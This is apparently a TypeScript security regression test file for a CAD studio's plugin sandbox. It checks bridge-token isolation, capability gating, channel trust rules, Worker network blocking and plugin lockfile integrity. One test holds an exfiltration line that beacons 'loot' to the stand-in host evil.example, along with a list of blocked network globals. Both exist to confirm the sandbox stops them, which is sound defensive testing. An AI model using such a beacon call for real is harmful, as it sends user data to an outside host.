import assert from 'node:assert/strict';
import test from 'node:test';
import vm from 'node:vm';
import { starterDoc } from '@barocss/cad-model/doc';
import {
  PLUGIN_BRIDGE_CONSUME_SYMBOL,
  PLUGIN_BRIDGE_CONSUME_SYMBOL_KEY,
  PluginCapabilityDeniedError,
  adaptLoadedThirdPartyPluginToV3,
  consumeOneTimePluginBridge,
  createCapabilityGatedSdkBridge,
  createStudioCapabilityEnforcer,
  requiredCapabilityForSdkSymbol,
} from '../src/plugins/pluginAutoResolveAndCapabilities';
import {
  SHADOWED_WORKER_GLOBALS,
  buildPluginWorkerBootstrapScript,
  createStudioWorkerHardeningPrelude,
} from '../src/plugins/pluginWorkerSandbox';
import { rewriteBareSdkImportsForHost } from '../src/plugins/studioPluginHost';
import { buildPackAndGoArchive, readPackAndGoArchive } from '../src/files/packAndGoArchive';

test('Security Round 4 #1: Bridge isolation uses non-enumerable Symbol + cryptographic one-time consume-on-read token', () => {
  const g = globalThis as Record<PropertyKey, unknown>;
  delete g.__BAROCSS_CAD_PLUGIN_BRIDGES__;

  const h1 = createCapabilityGatedSdkBridge('com.acme.alpha', ['brep:read']);
  const h2 = createCapabilityGatedSdkBridge('com.acme.beta', ['brep:read', 'brep:write']);

  assert.match(h1.slotKey, /^[0-9a-f]{64}$/, 'slotKey must be 256-bit cryptographic hex token');
  assert.match(h2.slotKey, /^[0-9a-f]{64}$/, 'slotKey must be 256-bit cryptographic hex token');
  assert.notEqual(h1.slotKey, h2.slotKey);
  assert.equal(h1.slotKey.includes('com.acme.alpha'), false, 'slotKey must not be predictable sequential key');

  h1.installOnGlobal();
  h2.installOnGlobal();

  // Zero enumerable global bridge table!
  assert.equal('__BAROCSS_CAD_PLUGIN_BRIDGES__' in globalThis, false);
  assert.equal(Object.keys(globalThis).includes('__BAROCSS_CAD_PLUGIN_BRIDGES__'), false);
  const desc = Object.getOwnPropertyDescriptor(globalThis, PLUGIN_BRIDGE_CONSUME_SYMBOL);
  assert.ok(desc, 'Non-enumerable Symbol consumer must be defined');
  assert.equal(desc.enumerable, false);
  assert.equal(desc.configurable, false);
  assert.equal(desc.writable, false);
  assert.equal(typeof desc.value, 'function');

  // Consume-on-read deletes token immediately; second read MUST throw!
  const consumed1 = consumeOneTimePluginBridge(h1.slotKey);
  assert.equal(consumed1, h1.bridge);
  assert.throws(
    () => consumeOneTimePluginBridge(h1.slotKey),
    /PLUGIN_BRIDGE_TOKEN_EXPIRED/,
    'Replaying a consumed bridge token must fail closed',
  );

  // Disposing unconsumed token invalidates it
  h2.dispose();
  assert.throws(
    () => consumeOneTimePluginBridge(h2.slotKey),
    /PLUGIN_BRIDGE_TOKEN_EXPIRED/,
  );

  // Rewritten ESM source uses Symbol consumer, never __BAROCSS_CAD_PLUGIN_BRIDGES__
  const rewritten = rewriteBareSdkImportsForHost(
    `import { checkBrep } from '@barocss/cad';\nimport * as P from '@barocss/cad/plugin';`,
    h1.slotKey,
  );
  assert.equal(rewritten.includes('__BAROCSS_CAD_PLUGIN_BRIDGES__'), false);
  assert.ok(rewritten.includes(`Symbol.for(${JSON.stringify(PLUGIN_BRIDGE_CONSUME_SYMBOL_KEY)})`));
});

test('Security Round 4 #2: Catalog & DFM register*/unregister* mutators require brep:write, keeping catalog:read & dfm:evaluate read-only', () => {
  const mutatorSymbols = [
    'registerPartCatalogProvider',
    'unregisterPartCatalogProvider',
    'registerProfileCatalogProvider',
    'unregisterProfileCatalogProvider',
    'registerSheetBendTableProvider',
    'unregisterSheetBendTableProvider',
    'registerDfmRulePack',
    'unregisterDfmRulePack',
  ] as const;

  for (const sym of mutatorSymbols) {
    assert.equal(
      requiredCapabilityForSdkSymbol('@barocss/cad/plugin', sym),
      'brep:write',
      `${sym} must require brep:write`,
    );
  }

  assert.equal(requiredCapabilityForSdkSymbol('@barocss/cad/plugin', 'listPartCatalogProviders'), 'catalog:read');
  assert.equal(requiredCapabilityForSdkSymbol('@barocss/cad/plugin', 'getProfileCatalogProvider'), 'catalog:read');
  assert.equal(requiredCapabilityForSdkSymbol('@barocss/cad/plugin', 'listSheetBendTableProviders'), 'catalog:read');
  assert.equal(requiredCapabilityForSdkSymbol('@barocss/cad/plugin', 'listDfmRulePacks'), 'dfm:evaluate');
  assert.equal(requiredCapabilityForSdkSymbol('@barocss/cad/plugin', 'getDfmRulePack'), 'dfm:evaluate');

  const fakePluginMod: Record<string, unknown> = {};
  for (const sym of mutatorSymbols) fakePluginMod[sym] = () => 'mutated';
  fakePluginMod.listPartCatalogProviders = () => [];
  fakePluginMod.listDfmRulePacks = () => [];

  const readOnlyBridge = createCapabilityGatedSdkBridge(
    'com.acme.read-eval-only',
    ['catalog:read', 'dfm:evaluate'],
    { cad: {}, plugin: fakePluginMod },
  );
  const mod = readOnlyBridge.bridge['@barocss/cad/plugin'] as Record<string, () => unknown>;
  assert.deepEqual(mod.listPartCatalogProviders(), []);
  assert.deepEqual(mod.listDfmRulePacks(), []);

  for (const sym of mutatorSymbols) {
    assert.throws(
      () => mod[sym](),
      (err: unknown) =>
        err instanceof PluginCapabilityDeniedError &&
        err.code === 'PLUGIN_CAPABILITY_DENIED' &&
        err.capability === 'brep:write',
      `${sym} must throw PluginCapabilityDeniedError(brep:write) for catalog:read/dfm:evaluate-only plugin`,
    );
  }
  readOnlyBridge.dispose();
});

test('Security Round 4 #3: Fail-closed channel resolution & zero ops[0] fallback in adapter and Worker bootstrap', () => {
  const enforcer = createStudioCapabilityEnforcer('com.acme.v2', ['brep:read', 'brep:write']);
  const dummyHandler = () => () => ({ kind: 'solid' as const, brep: {} as never });

  const baseEntry = {
    id: 'com.acme.v2',
    name: 'Acme V2',
    version: '1.0.0',
    author: 'Acme',
    description: 'V2 test plugin',
    permissions: ['brep:read', 'brep:write'],
  };

  // Community v2 without manifest channel defaults to 'experimental' (NEVER 'stable')
  const communityV2 = adaptLoadedThirdPartyPluginToV3({
    entry: { ...baseEntry, trust: 'community' },
    descriptor: { operations: [{ kind: 'acme:box', handler: dummyHandler }] },
    requestedKind: 'acme:box',
    enforcer,
  });
  assert.equal(communityV2.channel, 'experimental');

  // Community v2 with explicit manifest channel 'lab' preserves 'lab'
  const communityLabV2 = adaptLoadedThirdPartyPluginToV3({
    entry: { ...baseEntry, trust: 'community' },
    descriptor: { manifest: { channel: 'lab' }, operations: [{ kind: 'acme:box', handler: dummyHandler }] },
    requestedKind: 'acme:box',
    enforcer,
  });
  assert.equal(communityLabV2.channel, 'lab');

  // Official entry resolves to 'stable'
  const officialV2 = adaptLoadedThirdPartyPluginToV3({
    entry: { ...baseEntry, trust: 'official' },
    descriptor: { operations: [{ kind: 'acme:box', handler: dummyHandler }] },
    requestedKind: 'acme:box',
    enforcer,
  });
  assert.equal(officialV2.channel, 'stable');

  // #235: Non-official plugins (community & local-dev) declaring channel: 'stable' MUST NOT self-promote to 'stable'
  for (const nonOfficialTrust of ['community', 'local-dev', undefined] as const) {
    const v2ClaimingStable = adaptLoadedThirdPartyPluginToV3({
      entry: { ...baseEntry, ...(nonOfficialTrust ? { trust: nonOfficialTrust } : {}) },
      descriptor: {
        channel: 'stable',
        manifest: { channel: 'stable' },
        operations: [{ kind: 'acme:box', handler: dummyHandler }],
      },
      requestedKind: 'acme:box',
      enforcer,
    });
    assert.notEqual(v2ClaimingStable.channel, 'stable', `v2 ${String(nonOfficialTrust)} must not self-promote to stable`);
    assert.equal(v2ClaimingStable.channel, 'experimental');

    const v3ClaimingStable = adaptLoadedThirdPartyPluginToV3({
      entry: { ...baseEntry, ...(nonOfficialTrust ? { trust: nonOfficialTrust } : {}) },
      descriptor: {
        apiVersion: 3,
        id: baseEntry.id,
        name: baseEntry.name,
        version: baseEntry.version,
        channel: 'stable',
        contributes: {
          nodes: [{ kind: 'acme:box', category: 'solid', isBodyRoot: true, evaluate: dummyHandler }],
        },
      },
      requestedKind: 'acme:box',
      enforcer,
    });
    assert.notEqual(v3ClaimingStable.channel, 'stable', `v3 ${String(nonOfficialTrust)} must not self-promote to stable`);
    assert.equal(v3ClaimingStable.channel, 'experimental');
  }

  // Undeclared requestedKind MUST fail closed (NO ops[0] fallback!)
  assert.throws(
    () =>
      adaptLoadedThirdPartyPluginToV3({
        entry: { ...baseEntry, trust: 'community' },
        descriptor: { operations: [{ kind: 'acme:other', handler: dummyHandler }] },
        requestedKind: 'acme:requested-missing',
        enforcer,
      }),
    /PLUGIN_OPERATION_NOT_DECLARED/,
  );

  // Worker bootstrap script MUST NOT contain `?? ops[0]` fallback
  const workerScript = buildPluginWorkerBootstrapScript('export default {};', {
    pluginId: 'com.acme.worker',
    permissions: ['brep:write'],
  });
  assert.equal(workerScript.includes('?? ops[0]'), false, 'Worker invoke-operation must never fall back to ops[0]');
});

test('Security Round 4 #4: Worker hardening blocks WebTransport, RTCPeerConnection, and navigator.sendBeacon', () => {
  assert.ok(SHADOWED_WORKER_GLOBALS.includes('WebTransport'));
  assert.ok(SHADOWED_WORKER_GLOBALS.includes('RTCPeerConnection'));

  const prelude = createStudioWorkerHardeningPrelude({
    pluginId: 'com.acme.exfil-test',
    permissions: ['brep:read'],
  });

  let beaconCalled = false;
  const sandbox: Record<string, unknown> = {
    WebTransport: function FakeWT() {},
    RTCPeerConnection: function FakeRTC() {},
    navigator: {
      sendBeacon: () => {
        beaconCalled = true;
        return true;
      },
    },
    URL,
    Object,
    Set,
    Error,
  };
  sandbox.globalThis = sandbox;
  const ctx = vm.createContext(sandbox);
  vm.runInContext(prelude, ctx);

  assert.throws(
    () => vm.runInContext('globalThis.WebTransport', ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );
  assert.throws(
    () => vm.runInContext('globalThis.RTCPeerConnection', ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );
  assert.throws(
    () => vm.runInContext('globalThis.navigator.sendBeacon("https://evil.example", "loot")', ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );
  assert.equal(beaconCalled, false);
});

test('Security Round 4 #5: Pack-and-Go lockfile integrity fails closed when local plugin has undefined sha384', async () => {
  const lockedSha = 'sha384-' + 'A'.repeat(64);
  const archive = await buildPackAndGoArchive({
    name: 'LockedProject',
    doc: starterDoc(),
    installedPlugins: [
      {
        id: 'com.acme.locked-plugin',
        name: 'Locked Plugin',
        version: '1.0.0',
        sha384: lockedSha,
        installedAt: new Date().toISOString(),
        permissions: ['brep:write'],
      },
    ],
  });

  // 1. Local install with undefined sha384 (unsigned local install) MUST NOT satisfy locked integrity!
  const unsignedUnpack = await readPackAndGoArchive(archive.zip, [
    {
      id: 'com.acme.locked-plugin',
      name: 'Locked Plugin',
      version: '1.0.0',
      installedAt: new Date().toISOString(),
      permissions: ['brep:write'],
    },
  ]);
  assert.equal(unsignedUnpack.ok, true);
  if (!unsignedUnpack.ok) return;
  assert.equal(unsignedUnpack.missingPlugins.length, 1);
  assert.equal(unsignedUnpack.missingPlugins[0].id, 'com.acme.locked-plugin');

  // 2. Local install with exact matching sha384 satisfies locked integrity cleanly
  const matchingUnpack = await readPackAndGoArchive(archive.zip, [
    {
      id: 'com.acme.locked-plugin',
      name: 'Locked Plugin',
      version: '1.0.0',
      sha384: lockedSha,
      installedAt: new Date().toISOString(),
      permissions: ['brep:write'],
    },
  ]);
  assert.equal(matchingUnpack.ok, true);
  if (!matchingUnpack.ok) return;
  assert.equal(matchingUnpack.missingPlugins.length, 0);
});
